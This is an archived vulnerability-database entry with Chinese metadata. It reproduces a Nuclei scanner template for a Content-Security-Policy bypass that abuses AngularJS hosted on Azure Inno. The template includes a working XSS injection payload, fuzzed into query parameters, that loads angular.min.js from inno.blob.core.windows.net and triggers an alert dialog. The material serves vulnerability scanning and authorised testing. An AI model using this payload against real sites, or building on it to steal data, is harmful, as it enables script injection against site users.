---
title: 'azure-inno-csp-bypass: Content-Security-Policy Bypass - Azure Inno'
cve: ''
severity: 中危
type: ''
vendor: microsoft
product: Azure Inno
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/azure-inno-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/Q2llyWvvUTN213VX6qtlM8Dky8Uk1Yi7XiD6-VnobRStzthDlQb17KvOEOQlxuwzlcmrcPv88AD7VTg_t1iDFmhpEePlHuMzDQZyujXcYyiokaLe
references:
- https://s4e.io/tools/azure-inno-content-security-policy-bypass-scanner
- https://nuclei-templates.com/vulnerability/dast/
---

# azure-inno-csp-bypass: Content-Security-Policy Bypass - Azure Inno

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Q2llyWvvUTN213VX6qtlM8Dky8Uk1Yi7XiD6-VnobRStzthDlQb17KvOEOQlxuwzlcmrcPv88AD7VTg_t1iDFmhpEePlHuMzDQZyujXcYyiokaLe) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Azure Inno
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: azure-inno-csp-bypass

info:
  name: Content-Security-Policy Bypass - Azure Inno
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,azure-inno,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "azure.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: azure_inno_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - <body ng-app ng-csp><script src="//inno.blob.core.windows.net/new/libs/AngularJS/1.2.1/angular.min.js"></script><div ng-app ng-csp><div ng-focus="x=$event;" id=f tabindex=0>foo</div><div ng-repeat="(key, value) in x.view"><div ng-if="key == \'window\'">{{ [1].reduce(value.alert, 1); }}</div></div></div></body>

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "azure_inno_csp_xss == true"
# digest: 490a0046304402200a5202e270310d8c960ad4e5a42e2bfee37863f2532fe6e4c38cb5b6e796807f02200fbbe94cde8227aaeeebe95b9aa56e64074a7bc6decfeecba864578d10dc9754:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_azure-inno-csp-bypass-content-security-policy-bypass-azure-inno.yaml`](../../pocs/2025/2025_azure-inno-csp-bypass-content-security-policy-bypass-azure-inno.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/azure-inno-csp-bypass.yaml
- https://s4e.io/tools/azure-inno-content-security-policy-bypass-scanner
- https://nuclei-templates.com/vulnerability/dast/
